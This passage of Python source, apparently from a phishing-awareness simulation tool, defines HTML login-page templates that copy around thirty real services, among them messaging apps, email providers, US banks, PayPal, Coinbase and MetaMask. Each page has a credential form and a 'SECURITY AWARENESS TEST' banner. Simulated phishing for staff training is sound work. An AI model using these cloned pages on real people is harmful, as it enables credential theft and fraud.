button{width:100%;padding:12px;background:#07c160;color:#fff;border:none;border-radius:8px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo">WeChat</div>
<form method="POST"><input type="text" name="username" placeholder="WeChat ID or Phone" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _line_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>LINE</title>
<style>body{font-family:Arial;background:#06c755;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:12px;padding:40px;width:350px}
.logo{color:#06c755;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:8px;box-sizing:border-box}
button{width:100%;padding:12px;background:#06c755;color:#fff;border:none;border-radius:8px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo">LINE</div>
<form method="POST"><input type="text" name="username" placeholder="Phone number" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _kik_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Kik</title>
<style>body{font-family:Arial;background:#00bfe6;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:12px;padding:40px;width:350px}
.logo{color:#00bfe6;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:8px;box-sizing:border-box}
button{width:100%;padding:12px;background:#00bfe6;color:#fff;border:none;border-radius:8px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo">Kik</div>
<form method="POST"><input type="text" name="username" placeholder="Username" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _viber_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Viber</title>
<style>body{font-family:Arial;background:#7360f2;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:12px;padding:40px;width:350px}
.logo{color:#7360f2;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:8px;box-sizing:border-box}
button{width:100%;padding:12px;background:#7360f2;color:#fff;border:none;border-radius:8px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo">Viber</div>
<form method="POST"><input type="text" name="username" placeholder="Phone number" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _skype_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Skype</title>
<style>body{font-family:'Segoe UI',Arial;background:#00aff0;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:12px;padding:40px;width:350px}
.logo{color:#00aff0;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:8px;box-sizing:border-box}
button{width:100%;padding:12px;background:#00aff0;color:#fff;border:none;border-radius:8px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo">Skype</div>
<form method="POST"><input type="text" name="username" placeholder="Skype name, email, or phone" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign in</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _zoom_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Zoom</title>
<style>body{font-family:'Segoe UI',Arial;background:#2d8cff;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:12px;padding:40px;width:350px}
.logo{color:#2d8cff;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:8px;box-sizing:border-box}
button{width:100%;padding:12px;background:#2d8cff;color:#fff;border:none;border-radius:8px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo">zoom</div>
<form method="POST"><input type="text" name="email" placeholder="Email address" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _teams_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Microsoft Teams</title>
<style>body{font-family:'Segoe UI',Arial;background:#464775;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:12px;padding:40px;width:350px}
.logo{color:#464775;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:8px;box-sizing:border-box}
button{width:100%;padding:12px;background:#464775;color:#fff;border:none;border-radius:8px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo">Microsoft Teams</div>
<form method="POST"><input type="text" name="email" placeholder="Email, phone, or Skype" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign in</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _slack_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Slack</title>
<style>body{font-family:'Slack-Larsseit',Arial;background:#4a154b;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#4a154b;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:8px;box-sizing:border-box}
button{width:100%;padding:12px;background:#4a154b;color:#fff;border:none;border-radius:8px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo">slack</div>
<form method="POST"><input type="text" name="email" placeholder="Email address" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    # Email templates (similar structure)
    def _gmail_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Gmail</title>
<style>body{font-family:'Google Sans',Roboto,Arial;background:#f0f4f9;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:28px;padding:48px 40px;width:400px}
.logo{text-align:center;color:#1a73e8;margin-bottom:20px}
input{width:100%;padding:13px;margin:10px 0;border:1px solid #dadce0;border-radius:4px;font-size:16px;box-sizing:border-box}
button{width:100%;padding:13px;background:#1a73e8;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:30px;padding:12px;background:#e8f0fe;color:#202124;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo"><h1>Gmail</h1></div><h2>Sign in</h2>
<form method="POST"><input type="text" name="email" placeholder="Email or phone" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Next</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _yahoo_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Yahoo Mail</title>
<style>body{font-family:Arial;background:#720e9e;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:12px;padding:40px;width:350px}
.logo{color:#720e9e;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:8px;box-sizing:border-box}
button{width:100%;padding:12px;background:#720e9e;color:#fff;border:none;border-radius:8px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo">Yahoo</div>
<form method="POST"><input type="text" name="username" placeholder="Email address" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _outlook_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Outlook</title>
<style>body{font-family:'Segoe UI',Arial;background:#0078d4;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#0078d4;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#0078d4;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Outlook</div>
<form method="POST"><input type="text" name="email" placeholder="Email, phone, or Skype" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign in</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _hotmail_template(self) -> str:
        return self._outlook_template()
    
    def _aol_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>AOL Mail</title>
<style>body{font-family:Arial;background:#000;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:12px;padding:40px;width:350px}
.logo{color:#000;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:8px;box-sizing:border-box}
button{width:100%;padding:12px;background:#000;color:#fff;border:none;border-radius:8px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo">AOL</div>
<form method="POST"><input type="text" name="username" placeholder="Username" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _protonmail_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>ProtonMail</title>
<style>body{font-family:Arial;background:#6d4aff;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:12px;padding:40px;width:350px}
.logo{color:#6d4aff;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:8px;box-sizing:border-box}
button{width:100%;padding:12px;background:#6d4aff;color:#fff;border:none;border-radius:8px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo">ProtonMail</div>
<form method="POST"><input type="text" name="username" placeholder="Username" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _icloud_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>iCloud</title>
<style>body{font-family:-apple-system,BlinkMacSystemFont;background:#f5f5f7;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:12px;padding:40px;width:350px;box-shadow:0 4px 12px rgba(0,0,0,0.1)}
.logo{color:#000;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:8px;box-sizing:border-box}
button{width:100%;padding:12px;background:#0071e3;color:#fff;border:none;border-radius:8px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo">☁️ iCloud</div>
<form method="POST"><input type="text" name="appleid" placeholder="Apple ID" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _zoho_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Zoho Mail</title>
<style>body{font-family:Arial;background:#e42527;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:12px;padding:40px;width:350px}
.logo{color:#e42527;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:8px;box-sizing:border-box}
button{width:100%;padding:12px;background:#e42527;color:#fff;border:none;border-radius:8px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo">Zoho</div>
<form method="POST"><input type="text" name="username" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _yandex_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Yandex Mail</title>
<style>body{font-family:Arial;background:#fc3f1d;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:12px;padding:40px;width:350px}
.logo{color:#fc3f1d;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:8px;box-sizing:border-box}
button{width:100%;padding:12px;background:#fc3f1d;color:#fff;border:none;border-radius:8px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo">Yandex</div>
<form method="POST"><input type="text" name="username" placeholder="Username" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _mail_com_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Mail.com</title>
<style>body{font-family:Arial;background:#003399;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:12px;padding:40px;width:350px}
.logo{color:#003399;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:8px;box-sizing:border-box}
button{width:100%;padding:12px;background:#003399;color:#fff;border:none;border-radius:8px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo">Mail.com</div>
<form method="POST"><input type="text" name="username" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    # Financial templates
    def _paypal_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>PayPal</title>
<style>body{font-family:Helvetica,Arial;background:#f5f5f5;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:4px;padding:40px;width:400px;box-shadow:0 2px 8px rgba(0,0,0,0.1)}
.logo{color:#003087;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:14px;margin:10px 0;border:1px solid #ccc;border-radius:4px;font-size:16px;box-sizing:border-box}
button{width:100%;padding:14px;background:#0070ba;color:#fff;border:none;border-radius:4px;font-size:16px;font-weight:bold;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">PayPal</div>
<form method="POST"><input type="text" name="email" placeholder="Email or mobile number" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _venmo_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Venmo</title>
<style>body{font-family:Arial;background:#008cff;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:12px;padding:40px;width:350px}
.logo{color:#008cff;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:8px;box-sizing:border-box}
button{width:100%;padding:12px;background:#008cff;color:#fff;border:none;border-radius:8px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo">Venmo</div>
<form method="POST"><input type="text" name="username" placeholder="Username, email, or phone" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _cashapp_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Cash App</title>
<style>body{font-family:Arial;background:#00d632;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:12px;padding:40px;width:350px}
.logo{color:#00d632;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:8px;box-sizing:border-box}
button{width:100%;padding:12px;background:#00d632;color:#fff;border:none;border-radius:8px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo">$ Cash App</div>
<form method="POST"><input type="text" name="username" placeholder="Phone or email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _zelle_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Zelle</title>
<style>body{font-family:Arial;background:#6d1ed4;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:12px;padding:40px;width:350px}
.logo{color:#6d1ed4;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:8px;box-sizing:border-box}
button{width:100%;padding:12px;background:#6d1ed4;color:#fff;border:none;border-radius:8px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo">Zelle</div>
<form method="POST"><input type="text" name="email" placeholder="Email or phone" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _boa_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Bank of America</title>
<style>body{font-family:Arial;background:#012169;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#012169;font-size:28px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#012169;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Bank of America</div>
<form method="POST"><input type="text" name="username" placeholder="Online ID" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _wells_fargo_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Wells Fargo</title>
<style>body{font-family:Arial;background:#b31b1b;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#b31b1b;font-size:28px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#b31b1b;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Wells Fargo</div>
<form method="POST"><input type="text" name="username" placeholder="Username" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _chase_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Chase</title>
<style>body{font-family:Arial;background:#117aca;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#117aca;font-size:28px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#117aca;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">CHASE</div>
<form method="POST"><input type="text" name="username" placeholder="Username" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _citi_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Citi</title>
<style>body{font-family:Arial;background:#003b70;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#003b70;font-size:28px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#003b70;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">citi</div>
<form method="POST"><input type="text" name="username" placeholder="Username" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign On</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _capital_one_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Capital One</title>
<style>body{font-family:Arial;background:#004977;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#004977;font-size:28px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#004977;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Capital One</div>
<form method="POST"><input type="text" name="username" placeholder="Username" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _amex_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>American Express</title>
<style>body{font-family:Arial;background:#002663;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#002663;font-size:28px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#002663;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">American Express</div>
<form method="POST"><input type="text" name="username" placeholder="User ID" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _coinbase_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Coinbase</title>
<style>body{font-family:Arial;background:#0052ff;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:12px;padding:40px;width:350px}
.logo{color:#0052ff;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:8px;box-sizing:border-box}
button{width:100%;padding:12px;background:#0052ff;color:#fff;border:none;border-radius:8px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo">Coinbase</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _binance_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Binance</title>
<style>body{font-family:Arial;background:#f0b90b;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:12px;padding:40px;width:350px}
.logo{color:#f0b90b;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:8px;box-sizing:border-box}
button{width:100%;padding:12px;background:#f0b90b;color:#fff;border:none;border-radius:8px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo">Binance</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _kraken_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Kraken</title>
<style>body{font-family:Arial;background:#5741d9;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:12px;padding:40px;width:350px}
.logo{color:#5741d9;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:8px;box-sizing:border-box}
button{width:100%;padding:12px;background:#5741d9;color:#fff;border:none;border-radius:8px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo">Kraken</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _metamask_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>MetaMask</title>
<style>body{font-family:Arial;background:#f6851b;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:12px;padding:40px;width:350px}
.logo{color:#f6851b;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:8px;box-sizing:border-box}
button{width:100%;padding:12px;background:#f6851b;color:#fff;border:none;border-radius:8px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo">MetaMask</div>
<form method="POST"><input type="password" name="password" placeholder="Password" required>
<button type="submit">Unlock</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _robinhood_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Robinhood</title>
